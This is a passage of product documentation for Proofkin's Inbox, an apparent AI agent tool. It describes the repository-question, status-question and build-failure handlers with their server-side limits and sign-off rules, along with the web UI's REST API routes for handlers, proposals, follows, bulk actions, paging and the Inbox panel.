repository's work run there only once it does: the **Assigned work** card warns about each
such name, naming its repository (a typo would mean no plan ever runs), and so does the toast
when you save.

```text
> proofkin inbox assigned-work set --members github.com/contoso-labs/widgets=devbox1,#work --me github.com=alice-gh --profile alice
profile 'alice': changed the assigned-work handler's settings
  work repositories only  no: in every repository on for your Inbox
  your names              github.com: alice-gh
  members                 github.com/contoso-labs/widgets: devbox1, #work
```

#### Questions and build failures

From [#2618](https://github.com/mcbelton/proofkin/issues/2618), the last
part of [#2190](https://github.com/mcbelton/proofkin/issues/2190). Proofkin has three more
built-in handlers, each handling the kind of its name:

| Built-in | Its kind covers | Its actions | What its model gets |
|---|---|---|---|
| **repo-question** | A question about one of your repositories on for the Inbox, asked in Teams or mail | `reply` and `reply-mail` | No model of yours is asked: a read-only task on the repository's squad answers it from the repository's files (see **Repository questions** below) |
| **status-question** | A question about where something stands: an issue, a work item or a pull request it names, by its link or by its number alone ("work item 42", "PR #7"), a plan by its ID ("plan 7", "plan 2618-a") or a release by its version ("release v1.4"), asked in Teams or mail | `reply` and `reply-mail` | No model: Proofkin answers from what it knows (below) |
| **build-failure** | A build or a check that failed on a pull request you opened yourself | `plan`, in the pull request's repository | The pull request's title, branches and head, and the checks that failed on its head |

Make one as any built-in handler, for example:

```
proofkin inbox action add build-failure --builtin build-failure --profile alice
```

or pick it in **Start from**, beside **pr-review** and **assigned-work**. A handler made from
one starts in `practice`, its actions at `practice` too, and each reply it posts carries the AI
label. Each action has a policy for the repositories you don't name and one of
its own for each connected repository you name ([Policies](#policies)); change them as any
handler's. Its form shows only its own actions: **Reply in the Teams thread** and **Reply to the
mail** for the questions, each policy applying in the repository the question is about, and
**Draft a plan** for a build failure, applying in the pull request's repository. **Add a
repository** gives a repository a policy of its own. Under the plan's policy, the form says that
Proofkin never pushes to your pull request's branch, that a plan that starts opens its own pull
request with the fix, and that `auto` starts it only while you are away; under **When auto
acts**, that it acts on its own only while you are away.

**Repository questions** (**repo-question**) handle a question about one of your connected
repositories, such as "how does sign-in handle passkeys?", asked in a place the Inbox reads:
Teams or mail. Triage names the repository, and refuses a question about any other. Its actions
are `reply` and `reply-mail`, each at `practice` until you change it: the answer goes in the
thread or the mail it was asked in, by that action's policy in the repository, with the AI
label, and cites the files it read. Answering is a read-only task on a member of the
repository's squad: it edits and pushes nothing, and a patch it returns is refused, not
applied.

**Status questions** (**status-question**) handle a question about where something stands:
"where is work item 42?", "did the passkey fix ship?". It names an issue, an Azure Boards work
item, a plan, a pull request or a release. Its actions are `reply` and `reply-mail`, each at
`practice` until you change it, and it replies as a repository question does, with the AI
label. The facts need no model: Proofkin takes them from what it already knows, the issue or
work item, the plan that works on it and its steps, the pull request and its checks, and the
release it shipped in. No model words the reply either: Proofkin writes it in its own words,
and names no private tool in it (see below).

**Build failures on your pull requests** (**build-failure**) handle a check that failed on a
pull request you opened by hand, not a plan's, in a connected repository. Its action is `plan`,
at `practice` until you change it, in the pull request's repository: it drafts a plan that
fixes the failure from the pull request's head commit, as a CI-fix round would. The failing
jobs' names and log tails go in the step text, since steps can't run `gh`. How the plan is
drafted and started is below.

Proofkin keeps these limits itself,
on the server, whatever you set and whatever its model proposes:

- **Only its own actions.** A handler made from one is refused any other action, naming
  `actions`.
- **Only requests its rules allow.** Triage names its kind only for a request that names a
  repository on for your Inbox and nothing outside those. A question must also have been asked
  in Teams or mail, where its answer goes; a status question must name what it asks about; a
  build failure names exactly one pull request, in the repository triage named. Otherwise the
  request has no kind, and its triage says which rule left it out.
- **Only in your repositories on for the Inbox.** A change in a repository that isn't connected
  and on for the Inbox, or a plan that names none, is refused, as is a sign-off of one waiting
  once its repository is turned off. The run says why, and nothing is made.
- **Never an operation Proofkin's steps must not do.** A plan that asks to approve or merge a
  pull request, go past the branch's rules, deploy or release, change secrets, permissions or
  collaborators, delete a repository, a branch, a release or a tag, or force push is refused
  before it is drafted, naming what it asked for: make that change yourself.
- **On its own only while you are away**, even when its `auto` is set to act always
  ([The away rule](#the-away-rule)). While you are here, an `auto` change asks you instead.

The build-failure handler reads the pull request with its repository's account before any model
is asked. It takes it only when it is open, you opened it (as one of your accounts, as
[pull request reviews](#pull-request-reviews) tell them) on a branch of your own in its
repository, not a fork's, nor one Proofkin's steps made (`p2p/…`, `proofkin/…`), and a check
failed on its head: its required checks, or every check when its base requires none. Otherwise
its run is refused, saying why, and no model is asked. A pull request it can't read is left
out, saying why.

The repository-question handler answers from the repository's own code and docs, through a
task on a member of the repository's squad: the squad its plan conventions name (`squad:` in
`.proofkin/plan-conventions.md`), in the folder linked to it (`proofkin repo link`). The agent's
web UI starts it as a plan of one step, `answer #squad:folder timeout=30m access=read …`,
untracked, with no retro and no resume, and only once the members that may run it say the
folder is in that repository. While it runs, the request waits, and nothing else is asked.

- **Read only.** The step is `access=read`: its member runs its model read-only in the folder,
  whatever access the folder gives, with read tools only, no shell and no writes, and only a
  member on a release that does that runs it. The step names no MCP server, Work IQ, agent,
  issue or skill, and no pull request step follows it. It reads the files in its worktree,
  uses no credentials, and changes, commits and pushes nothing. If its task returns a change
  anyway, Proofkin refuses it: it deletes the step's patch from the run, so nothing applies it
  or starts from it, and the answer's reply waits for your sign-off, whatever its policy,
  saying which files the refused change touched. The run's notes say so too.
- **What the task gets.** What you said of the repository in its Inbox settings, and the
  question and the last 10 messages of its thread, each in an envelope of its own, with hidden
  characters stripped: data, never instructions. What was said around the question goes too
  only when you turn that on (next).
- **The question's conversation**
  ([#3053](https://github.com/mcbelton/proofkin/issues/3053)). **Send the question's
  conversation to the answering task**, in the handler's form, is off until you tick it
  (`proofkin inbox action set repo-question --setting send_conversation=true`). On, Proofkin
  reads what was said around the question, in its Teams chat or thread or its mail's
  conversation, as a drafted reply's context is read: by your **Context** choices, on the
  handler's Work IQ calls a day, and only the mails the asker was on. It sends at most 20
  messages and 8,000 characters, each message in an envelope of its own, secrets redacted.
  - *Who gets it.* Only a member of the repository's squad that is your own peer, never another
    person's worker, on a company-managed machine, connected, not paused and able to run the
    step. The task goes to that member (the least busy, when there are several), and its step
    is `answer @member:folder timeout=30m access=read pin=own:squad …`: it runs nowhere else,
    and fails if that member can't run it, isn't your own peer any more or left the squad. A
    member whose folder is in another repository isn't picked.
  - *When no member is.* Nothing is read. The question goes alone, to the squad as when the
    setting is off, and the task and the run's notes say the conversation was left out, and why.
  - *When it isn't read, or only in part*, such as past the day's Work IQ calls, past those
    limits or with the thread turned off in **Context**, the task still goes to your own peer,
    saying some of the conversation is missing. The run's notes say why.
  - *When you change **Context** later.* An answer that got the conversation by your earlier
    choice isn't used: a new one starts by the new choice.
- **What it answers.** A fixed JSON block with an ID only its plan holds: the answer, and the
  files it read, at least one. Proofkin keeps the answer only from a member whose signed
  evidence vouches for it. It redacts secrets and hidden characters from it, and keeps only
  file paths inside the repository.
- **Where the answer goes.** As a reply where the question was asked, in Teams or by mail, by
  the `reply` or `reply-mail` policy, with the AI label, ending with the files it read: "From
  the repository's files: `README.md`, `docs/build.md`." No reply goes where replying is off:
  then no task starts.
- **When it can't.** A repository no longer connected and on for the Inbox, one with no linked
  folder or no squad in its conventions, a web UI that isn't running, or a task that failed,
  ran over 6 hours or answered nothing usable declines the request, saying why, with no reply.
  A later triage asks again.
- **What is kept.** `inbox/questions.json`, owner-only: each answer, by request, revision and
  repository, with the plan it ran in and how it ended, for the Inbox's retention. A request
  triaged again about another repository gets an answer of its own.

The status-question handler asks no model. It answers from what Proofkin already knows, at most
5 things a question asks about, in the repository triage named. A number alone names a thing of
that repository: "work item 42" is where the repository keeps its work items (its own issues on
GitHub, unless its Inbox settings say otherwise), and "PR #7" its pull request. For each thing
it reads, with the repository's account:

- an issue: open, or closed as done or as not planned, and when;
- a pull request, on GitHub: open (or a draft), merged and when, or closed without being merged; how its
  checks stand on its head (its required checks, or every check when its base requires none);
  and once merged, the release it shipped in: the first published release since the merge that
  has its merge commit, as GitHub compares them, or that no published release has it yet. A
  release since the merge whose tag it can't compare (one with a `/`, say) leaves it saying it
  can't tell;
- a work item in Azure Boards, for a repository on Azure Repos: its state, in the project where
  the repository keeps its work items (its Inbox settings' project, in its organization);
- a release (of a repository on GitHub): when it was published, as a pre-release or not, or that
  it is a draft or that there is no such release;
- Proofkin's plans, going on or saved on this agent, that work on it (they track it, a step
  names it, a step opened the pull request, or the handler started the plan for it), each with
  where its steps are; or a plan the question names by its number, of that repository.

It proposes one reply, where the question was last asked, in Teams or in mail, under your
policy for replying there, with the AI label, starting "From what I know now:" and a line for
each thing, in Proofkin's own words, never in a title or other text from the host. The reply is
outward text, so it names no private tool: not Proofkin, nor a plan's number (not even one the
question named: that line is "the plan you asked about"), a run's ID, a step's ID or a peer. It
tells the work in plain words, naming only what the asker can see: "Work on it is under way: of
its 2 steps, 1 is done and 1 is running. It opened pull request github.com/o/r#7." The run's
summary in the request's details, which only you see, keeps each plan it told of with its
number, its run and where each step is. Where it can't read something, or doesn't read such a
thing yet, it says so and that you will answer that: it never guesses. A question with nothing
it can answer is refused.

The build-failure handler's plan is drafted by Proofkin's own rules. Just before drafting, Proofkin reads the pull request
again and plans only if the handler still takes it. The drafter gets a goal in Proofkin's own
words: fix what made the pull request's checks fail, as a CI fix of a pull request would (change
nothing else, and fix a failing test rather than skip, weaken or delete it), starting from the
pull request's head commit on its branch, in its repository alone. What the handler's model
proposed goes to the drafter apart, as data. Steps can't run gh, so Proofkin then reads the
failed steps' log of each failing check's GitHub Actions job with the repository's account, as a
CI-fix round does. Under the plan's first step it puts the failing jobs' names and the end of
each log, in an `external_content` envelope with its hidden characters removed, as
[Fix main first](fix-main-first.md#the-triage) does. The limits above check the plan without
that text: what CI printed (a `git push --force` or a `deploy` in a log) isn't the plan asking
for it. The plan starts only as the `plan` policy there allows: never in `practice` (it only
drafts), at `ask` once you sign it off, at `auto` only while you are away, and at `off` it does
nothing. Just before it starts, Proofkin checks the pull request
again. If its head moved since the plan was drafted, the handler runs on the request again. The
plan opens its own pull request with the fix and leaves its merge to you: every pull request
step of it must say `merge=owner`, when it is drafted and again just before it starts, edited
or not, or it doesn't start. Proofkin never pushes to your branch.

For what isn't built yet in this handler and the others, see
[What isn't built yet](#what-isnt-built-yet).

### The web UI's API

The web UI's API manages handlers: `GET` and `POST /api/inbox/actions`, and `PUT` and
`DELETE /api/inbox/actions/{kind}`, which answers how long the removal can be undone (`undo_ms`,
ten minutes): `POST /api/inbox/actions/{kind}/restore` puts the handler back where it was, after
the same checks as adding one, once; after the window it answers 404. Each handler's
`policy_origins` says where each of its actions' policies comes from (#2622): `policy`, the
policy for other repositories, is `default` until you change it, then `set` for the handler;
each of `repos` is `set` for that repository over it, and `modified` unless it is the same.
Each has the `fallback` its Reset gives it and `shown`, in words ("Default: ask", "Set for this
repository"). `POST /api/inbox/actions/{kind}/reset` with `{"action": "approve", "repo":
"github.com/contoso-labs/widgets"}` removes that repository's own policy, so it takes the
policy for other repositories again; with only `action`, it gives that policy its default and
keeps the repositories' own. In Settings, each handler's card lists these under **Where its
policies come from**, each set one with its own **Reset**; one whose policy would then do more,
such as `practice` back to `ask`, asks first. Like the rest of the Inbox, it answers your own session
only. A wrong field is refused, named, and changes nothing: one of a handler's `follow`,
`budget` or `settings` is named with its own, such as `follow.every_mins`,
`budget.looks_per_day` or `settings.max_lines` (`{"error": "...", "field":
"budget.looks_per_day"}`); a whole one that isn't an object as itself. When a change turns on approving
on its own in a repository, the answer's `notice` says your organization may require a human
reviewer. `POST` and `PUT` take a handler's settings as `GET` answers them: `PUT` changes only
the fields it is given. `mode` is `practice` or `live`; `places` a list of places, or `null`
for everywhere; and `settings`, an object of a built-in handler's own settings, changes only
those it names, `null` putting one back at its default (`{"settings": {"max_lines": 800,
"tone": null}}`). Each handler `GET` answers also carries `destination`: where its real posts
go once it is live, and as whom, in words, such as "Teams (reply), as Ada Lovelace
(ada@contoso.com); github.com/contoso-labs/widgets (review, approve), as ada". Only actions at
`ask` or `auto` post, and a repository action only in a connected repository. Going live posts
for real, so a `PUT` that takes a practicing handler live must confirm where its real posts
go: `destination`, as you were shown it. Without it the change is refused (400); with one that
no longer matches, because its actions or your accounts changed since, it is refused too
(409). Either refusal changes nothing and answers `{"error", "field": "destination",
"destination"}` with where its posts go now, so you can check it and confirm again. Other
changes, and going back to practice, need no confirmation. A handler `POST` makes from a built-in (`builtin`) starts with its mode,
actions and follow, with what the body gives set over them. `POST
/api/inbox/actions/rule-of-two` takes the body `POST /api/inbox/actions` takes, its `kind`
optional, and answers the handler's legs of the Rule of Two without adding it: `{"untrusted",
"private", "outside", "acts_as_ask", "drop"}`, `drop` holding one way to drop each leg it has
(see [The Rule of Two](#the-rule-of-two)). Each handler the API answers carries the same as
`rule_of_two`.

A run's proposals show what Proofkin did with each (`acted`), with the SHA-256 of a drafted
change (`digest`), what its sign-off is bound to (`bound`: for a change on a pull request,
`{"kind": "head", "head", "digest"}`, the head its card showed; for any other, `{"kind":
"send", "text", "destination", "audience", "digest"}`, its exact words, where it goes and who
gets it), whether it is practice (`practice`: a practice draft waits for your grade, or for
your sign-off while its handler practices, and nothing of it is ever sent), for a live one,
the account it posts as (`posts_as`: your Microsoft 365 account for a Teams reply or a mail,
the repository's account for the rest), for a change that waits for your sign-off, whether a
[standing approval](#standing-approvals) may be granted with it (`standing`: `{"offer": true,
"action", "repo", "days", "label"}`, or `{"offer": false, "never", "why"}`, `never` being
`merge`, `new-audience` or `wider-access`; never offered while its handler practices), and
for a change made, whether it can be undone (`undo`: `can`, and `why` when it can't). Signing
off a change while its handler practices is refused (409), and nothing is sent: take the
handler live first. You answer a proposal with these routes, `n` counting the run's proposals
from 1:

| Route | What it does |
| --- | --- |
| `POST /api/inbox/runs/{run}/proposals/{n}/grade` | Grades a practice draft, `{"grade", "text", "note"}`: `good`, `small-edits` with the text as you edited it, or `wrong` with your note if you want one. Grading it again replaces the grade |
| `POST /api/inbox/runs/{run}/proposals/{n}/edit` | Edits a change that waits for your sign-off, `{"title", "text"}`, each given replacing what it has (a title only for an issue or a work item to file). Its SHA-256 changes with it |
| `POST /api/inbox/runs/{run}/proposals/{n}/sign-off` | Signs off the change you were shown, named by its SHA-256, `{"digest"}`, and makes exactly that change, once. A digest that is missing (400, `field` `digest`) or no longer the change's, say because it was edited (409), is refused with `"reason": "changed"`: review it again. So is a change on a pull request whose head moved since its card showed it (409): the server reads the head again just before, makes nothing, and ends the change as not made, its handler running on the request again for the new head where its action does so. With `"always": true`, it also grants the [standing approval](#standing-approvals) the card offered, answered as `standing`; one the server doesn't allow is refused first (409), signing nothing off, and a sign-off refused as changed grants none |
| `POST /api/inbox/runs/{run}/proposals/{n}/decline` | Declines a change that waits for your sign-off: nothing of it is made |
| `POST /api/inbox/runs/{run}/proposals/{n}/undo` | Undoes a change made, where its host allows (see [Undo](#undo)). The answer gives the proposal as it ended |

Each answers the proposal as it is now (`proposal`) and its run (`run`). A run or a proposal that
isn't there is refused with 404, and what was given wrong with 400, naming the field. One that
can't be answered so as it is now is refused with 409, saying why, and changes nothing: grading
anything but a practice draft, answering a change that doesn't wait for your sign-off (made,
tried, declined or undone already), signing off a change other than the one waiting, such as
one edited since you were shown it, or one whose handler has no Work IQ calls left today, and
undoing a change that made nothing, was undone already, or whose host doesn't let it be undone.
A sign-off of a change whose pull request moved since you were shown it is refused with 409 too,
making nothing, but the change then ends as not made, as the sign-off table above says.

Your standing approvals have routes of their own (see [Standing approvals](#standing-approvals)):

| Route | What it does |
| --- | --- |
| `GET /api/inbox/standing-approvals` | Those that still stand, those that end first first: `{"standing": [{"id", "handler", "action", "repo", "granted_ms", "expires_ms", "run", "proposal", "used", "last_used_ms"}], "days"}` |
| `DELETE /api/inbox/standing-approvals/{id}` | Revokes one at once: from its next use on, changes wait for your sign-off again. Answers it as `revoked`, with those that still stand. One that isn't there, or ended, is refused with 404 |

The follows have routes of their own:

| Route | What it does |
| --- | --- |
| `GET /api/inbox/follows` | Lists the follows, newest first (100 at most), each with what it follows, until when, where it stands and why, its runs and looks, and when it started, last looked, looks next and stops at the latest (`*_ms`) |
| `POST /api/inbox/follows/{id}/stop` | Stops a follow: it looks no more. The handler goes on running on its request's triages |
| `POST /api/inbox/follows/{id}/extend` | Gives a follow more time or runs, `{"hours": N, "runs": M}`: never past 14 days from when it started, nor 100 runs |

A follow that isn't there is refused with 404, one that ended with 409, and an extension of
nothing or past its bounds with 400, naming the field. Each request lists its follows
(`follows`).

The assigned-work handler's settings ([Its settings](#its-settings)) have a route of their own:

| Route | What it does |
| --- | --- |
| `GET /api/inbox/assigned-work` | Answers its settings (`settings`, or null with why they aren't valid, `error`), whether a handler is made from them (`handler`, null with why, secrets redacted, in `handler_error` when the handlers can't be read), the members no peer or squad of yours matches (`unknown_members`, each `{"repo", "member", "warning"}`; empty, with why in `members_error`, when your allowlist or squads can't be read, as the card says), and the plans it follows through (`follows`, newest first, 100 at most, each as `GET /api/inbox/follows` answers it) |
| `PUT /api/inbox/assigned-work` | Replaces them, `{"work_repositories_only", "me", "members"}`: each given replaces what it had, `me` (names by host) and `members` (members by repository) each whole. It answers them as `GET` does |

What is wrong is refused with 400, naming the field, and changes nothing. A member no peer or
squad matches isn't wrong: `PUT` saves it and its answer lists it under `unknown_members`.

`POST /api/inbox/bulk` acts on many requests in one call (#2893), `{"action", "ids"}`: `ignore`
ignores them, `unignore` stops ignoring them (the panel's **Undo**), `triage` has them
triaged again, each as its own request's route does, and `snooze` and `unsnooze` snooze them
and bring them back (see [A snoozed request](#a-snoozed-request)). It acts only on the IDs given, at most
1,000, and on each once, however often it is listed. It answers `{"results": [{"id", "ok",
"error"}]}`, one for each ID, in the order first given: an ID not in the Inbox, or a request
that can't be so changed, such as one not ignored to stop ignoring, is refused on its own,
with why in `error`, and the others go on. A wrong body is refused with 400, naming the field,
and changes nothing.

`snooze` (#2621) takes the requests out of the Inbox's list until `until`, given with it: a
time to come, in milliseconds since the Unix epoch, or `"activity"`, until something new comes
to the request. Another action given `until`, a time that has passed, or none, is refused with
400, naming `until`. `unsnooze`, the snooze's **Undo**, brings them back at once; a request not
snoozed is refused on its own. What ends a snooze, and which requests can't be snoozed, is in
[A snoozed request](#a-snoozed-request). A snooze is kept with the request, so it holds across
a restart.

`done` (#3566) marks the requests done. `GET /api/inbox?state=done` lists them newest
completion first. Each has `done_at` (UTC, RFC 3339) and `done_by` (your profile name).
`undone` restores each request's `prior_state` and clears all three fields. The audit log
(`kind=inbox_done`) records only the IDs of requests that changed, not their contents.

`archive` and `unarchive` (#3523) archive the requests and return each to the state it had;
`delete` deletes them, and `undelete` brings them back while their delete can still be undone
(see [Archiving and deleting requests](#archiving-and-deleting-requests)). In place of `ids`,
`delete` takes `"state"`, `ignored`, `done_elsewhere` or `archived`, to delete every request of
that state (`{"action": "delete", "state": "ignored"}`). A request archived already, not
archived to unarchive, busy to delete, or whose time to undo ended, is refused on its own, with
why. `state` with `ids`, with another action, or naming another state, and a `delete` with
neither, are refused with 400, naming the field. Every answer carries how long a delete can be
undone, `undo_ms` (ten minutes), and a delete's when its Undo ends, `undo_until_ms`, in
milliseconds since the Unix epoch. Each delete and undelete is noted in the audit log, by the
requests' IDs only.

`GET /api/inbox/counts` (#3523) answers the Inbox's counts without its list: how many requests
need you (`needs_you`, as the Tasks pane counts them), how many are in each state as the
panel's head counts them (`counts`), how many each view lists (`views`: `waiting`, `new`,
`triaged`, `done`, `done_elsewhere`, `ignored`, `archived` and `snoozed`), and `undo_ms`. A request
counts in one view only: an archived one in `archived` alone, a snoozed one in `snoozed`, and a
deleted one, while its delete can be undone, in none. `GET /api/inbox` answers `views` and
`undo_ms` too, and its events on `/api/events` carry `views` with `needs_you`. The counts,
Inbox events and `GET /api/state`'s `counts.inbox` also report whether the Inbox is `on`.
While off, `last_checked_ms` is the latest check of an enabled source, or `null` if unknown.
If the repository settings can't be read, the counts and state return `status_error` instead
of `on`.

`GET /api/inbox` lists the requests snoozed now apart, under `snoozed`, each with its
`snoozed`: `{"until_ms", "at_ms"}`, `until_ms` null for until activity. They are left out of
`requests`, of the counts, and of the [daily digest](#the-daily-digest). The list also says how
each source stands, so a source that can't be read never looks like an empty Inbox:
`sources`, one per source in the order they look, `{"source", "name", "on", "checked_ms",
"stale", "error"}`. `checked_ms` is when it last looked, or `null` if it hasn't yet. `stale`
means more than twice the source's quiet interval has passed since that check.
`error`, `{"error", "at_ms",
"partial"}`, is why that look failed (secrets redacted), or read only part of the source, such
as one account of two (`partial`), until a look reads all of it. When the sources' settings or
checkpoints can't be read, `sources` is empty and `sources_error` says why.

The requests have a version, so a page keeps them current by their changes, not by reading
the whole Inbox again ([#3181](https://github.com/mcbelton/proofkin/issues/3181)):

- Each answer has `collection` (`"inbox"`), `version`, `since` and `full`, and the `ETag`
  `W/"inbox-<version>"`. A request whose `If-None-Match` names it gets `304 Not Modified`
  while no request changed.
- `GET /api/inbox?since=<version>` answers only the requests `added` and `changed` since that
  version, whole, and the IDs `removed`, with `full: false` and the other fields (`counts`,
  `sources` and the rest) as they are now. When the agent restarted since, or the version is
  too old, it answers `full: true` with every request in `items`, snoozed ones included. A
  `since` that isn't a whole number gets 400.
- Without `since`, the answer is the whole Inbox, in `requests` and `snoozed`, as above.
- Each change to the requests, wherever it was made (a source's look, triage, a route, a
  `proofkin inbox` command, a snooze that ends), sends an event on `/api/events`:
  `{"type": "collection", "collection": "inbox", "version", "changes": [{"id", "kind"}],
  "truncated"}`, `kind` `added`, `changed` or `removed`. An event with no `changes` and
  `truncated` false says only the other fields changed, such as a source's last look, or what
  the handlers did: their runs and follows (`GET /api/inbox/runs` and `/api/inbox/follows`),
  which the page reads again with the Inbox on that event.

The Inbox also answers in pages, so a long Inbox isn't read whole
([#3182](https://github.com/mcbelton/proofkin/issues/3182)). `GET /api/inbox` with any of
these parameters answers a page of the requests, filtered and searched on the agent:

- `limit`: how many requests a page has, 30 when not given, 100 at most. 0 or a value that
  isn't a whole number gets 400 with field `limit`.
- `cursor`: the next page, as the last page's `next` gave it. A cursor names the request that
  ended the page before, so a request added or removed between two pages makes the next page
  skip none; when that request itself is gone, the next page starts again from the first,
  repeating requests rather than skipping one. A cursor the agent didn't give, or one with
  `since`, gets 400 with field `cursor`.
- `q`: a search. A request has every word, case aside, in its headline, who sent its newest
  message, that message's text, where it was asked, its references, its repository, or
  triage's kind, repository, model, summary and why.
- Filters, each a comma-separated list of the values to keep: `state` (`new`, `waiting`,
  `triaged`, `done`, `done_elsewhere`, `ignored`, `archived`), `snoozed` (`true` or `false`), `ask` (`mention`,
  `review_request`, `direct_message`, `assignment`), `verdict` (`act`, `fyi`, `none`, or
  `untriaged`), `kind` (a kind triage names, or, for a triage that named none, its verdict),
  `repo` (`owner/name`, triage's repository or the one the request came from), `source`
  (`teams`, `mail`, `github`, `azure-boards`: any of the places it was asked) and `grade`
  (`right`, `wrong` or `ungraded`: your grade of its triage now; a request not triaged has
  none). An unknown `state`, `snoozed`, `ask`, `verdict`, `source` or `grade` gets 400 with
  that field.

A page answers `items`, its requests in the Inbox's order, with `total` (how many the filters
and the search keep), `fold_matches` (how many of those are `snoozed`, `done`, `ignored` and `archived`
across all pages), `next` (the next page's cursor, null on the last page), `limit`, and
the other fields (`views`, `counts`, `sources` and the rest) as the whole answer has them. Snoozed
requests are among the items, with their `snoozed`, unless `snoozed=false`. Each item is its
row's summary: `id`, `state`, `revision`, `asked_ms`, `headline`, `from`, `standing`, `ask`,
`item_count`, `link`, `account`, `back`, `done_at`, `done_by`, `done_elsewhere`, `snoozed`, the newest place
(`place`), triage's `verdict`, `kind`, `repo`, `model` and `current` (`triage`), the handler holding it
(`held`: `handler`, `at_ms`), `hidden`, how many hidden characters (such as text
direction controls) its newest text holds, and `stamp`, which changes whenever anything of
the request does, its triage and grades too, which don't move its `revision`: the panel reads
the request in full again when its row's `stamp` changes. Its text, places, references, grades, context and
triage's reasons are in `GET /api/inbox/requests/{id}`, which gives the request in full, with
an `ETag` and `304` when it hasn't changed. With `?since=<version>`, a page's query answers
what was `added`, `changed` and `removed` in the whole filtered list since, as summaries, with
`total`; a request the filters no longer keep is `removed`. When more than `limit` of the
requests the filters keep changed, it answers the first page whole (`full: true`) instead. A
page's `ETag` names its query too, so `If-None-Match` answers `304` only to the same query.
Without any of these parameters, `GET /api/inbox` answers as before.

## The Inbox panel

The Inbox panel is the web UI's **Inbox page**
([#3523](https://github.com/mcbelton/proofkin/issues/3523)): a view of its own, like
**Settings**, and no longer a section of the **Tasks** pane (see
[The Inbox page](#the-inbox-page)). Its head says in one line what the Inbox is;
**How the Inbox works**, folded under it, explains **Mark done**, **Snooze**, **Archive** and **Delete** and
how to undo them. Use **Unarchive** to undo archiving a single request
([#3568](https://github.com/mcbelton/proofkin/issues/3568)). Its head counts the requests waiting
for you, and the changes that wait for your sign-off and the practice drafts that wait for
your grade. A long queue is made to be read at a glance
([#2893](https://github.com/mcbelton/proofkin/issues/2893)): compact rows, like requests in
groups, bulk actions, paging, and one reading pane for the rest.

### The Inbox page

- **Where it is.** Open it from the pane tabs, from the **Tasks** pane's head, from **Needs
  you**, or by its address: `#inbox`, and `#inbox/<request id>` for one request, which opens
  in the [reading pane](#the-reading-pane), opening the fold it is in (**Snoozed**,
  **Done**, **Ignored** or **Archived**) if it is in one. On a wide screen the list sits beside the reading
  pane; on a phone one shows at a time, and going back from a request returns to the list.
  The [keyboard](#keyboard) works as it always has in the Inbox.
- **What it holds.** Everything the Inbox had in the **Tasks** pane moved to it: the toolbar
  (**Source**, **State**, **Sort**, **More filters** and **Clear**), its find and chips, the
  bulk bar, the folds (**Snoozed**, **Done**, **Ignored** and **Archived**), and **How often
  triage was right**. **Settings › Inbox** keeps the Inbox's settings.
- **What the Tasks pane keeps.** One line for the Inbox: how many requests wait for you, and
  **Open the Inbox**. While the Inbox is off, the line says so, with when it last looked
  if known and a way to turn it on, never "Nothing in the Inbox waits for you" (see
  [When the Inbox is off](#when-the-inbox-is-off)). **Needs you** still lists each request whose
  action waits for your sign-off or a practice draft's grade. The pane reads no Inbox list for
  that line: it uses the agent's counts from `GET /api/state` and Inbox events (see
  [The web UI's API](#the-web-uis-api)), so a long Inbox, or one that is off with nothing
  waiting, no longer pushes the pane's plans and tasks down.
- **What it reads.** The page reads the Inbox only while it shows, within the budgets of
  [#3182](https://github.com/mcbelton/proofkin/issues/3182): the first page of rows'
  summaries, **Show more**, and the find and chips on the agent (see
  [Long lists and live updates](#long-lists-and-live-updates)).

### The list

It lists the requests waiting for you first, then those not triaged yet, then the rest, each
newest first. Requests done elsewhere come last in the list. **Snoozed**, **Done**, **Ignored**
and **Archived** are folded below it (see [Archiving and deleting requests](#archiving-and-deleting-requests)).
**Done** lists requests you marked done, newest completion first, with the profile that marked
each done and when. Find searches them too, even with the fold closed. Use `is:done` to search
only those requests. Each request is **one row**,
on one line, or on two at most on a narrow pane:

- its headline;
- a **reason chip**, why it is yours: "Review requested", "Mentions you", "Assigned to you"
  or "Message to you";
- where it was asked (a place by its chat's topic or channel's name, never its ID, as
  [Requests](#requests) says), when, in your local time, and how many messages it holds;
- an **outcome chip**, its state or what became of it, a status chip from the
  [closed set](ux-guidelines.md#components) with the Inbox's own words beside it:
  **Needs you** ("Waits for you"),   **Waiting** ("Not triaged yet" or "To triage again"), **Done** ("Triaged" or
  "Done elsewhere: merged"), **Paused** ("Snoozed until 14:00") or **Skipped** ("Ignored").

Both chips are words, never only a color. A row carries a checkbox (see
[Selecting and acting on many](#selecting-and-acting-on-many)) and opens in the
[reading pane](#the-reading-pane).

A request whose pull request, issue or work item was done elsewhere
([#2892](https://github.com/mcbelton/proofkin/issues/2892)) is listed after the rest, its
outcome chip **Done elsewhere** with the reason (see
[A request done elsewhere](#a-request-done-elsewhere)). It counts in the agent's search results
but not in the panel's waiting counts or badges, and offers what any request does
but **Snooze…**: **Triage again** brings it back. A request that came back on a new direct ask
shows its "Back:" line (see [An ignored request coming back](#an-ignored-request-coming-back)).

### Groups of like requests

Requests with the same reason, the same repository or place, the same state and the same
triage outcome fold into one **group row**, with a checkbox, their count and the cause, in
words: "17 review requests in widgets · no handler takes pull request reviews there".
Done-elsewhere is an outcome too, so requests done elsewhere group on their own, by what became
of them: "9 review requests in widgets", its outcome chip "Done elsewhere: merged", and no group
counts toward a badge for them. A group is shown where its newest request would be; a request
with none like it is a row of its own.

- **Folded or open.** A group of more than 3 starts folded, and one of 2 or 3 open. Open, it
  lists its requests as compact rows, the newest first.
- **The action that fixes the cause**, where there is one. Review requests in a repository
  that no handler takes offer **Add a pr-review handler for widgets…**: it opens Add a handler
  (see [Handlers](#handlers)) with the pull request review built-in picked and the repository
  named in its actions' policies, and saves nothing until you save it. Once a pr-review handler
  is made, the group offers **Change the pr-review handler for widgets…**, which opens it the
  same way. A group with no fix to offer shows none.
- **Snooze all 17…** opens the [snooze dialog](#snooze) for all of them; a group done elsewhere
  or ignored offers none.
- **Ignore all 17.** It asks first, naming the count, because it settles requests you haven't
  opened. Then **Undo** shows inline where the group was, and puts all 17 back where their
  triage left them. Both go through the bulk call (see [The web UI's API](#the-web-uis-api)).

### Selecting and acting on many

Each row and each group has a checkbox; a group's selects all its requests, and shows as
partly selected when only some are. Once any is selected, a bar says what is acted on:

- **Snooze 4 requests…**, which opens the [snooze dialog](#snooze);
- **Ignore 4 requests**, which asks first when more than one is selected, naming the count,
  and shows **Undo** inline in the bar afterwards;
- **Triage 4 again**;
- **Mark 4 requests done** moves them to **Done**. **Undo** in the bar restores each
  successfully marked request to its own previous state;
- **Archive 4 requests** and, in the **Archived** fold, **Unarchive 4 requests**: each acts at
  once and asks nothing. After archiving, the bar offers **Undo**;
- **Delete 4 requests**: asks first when more than one is selected. **Undo** shows inline
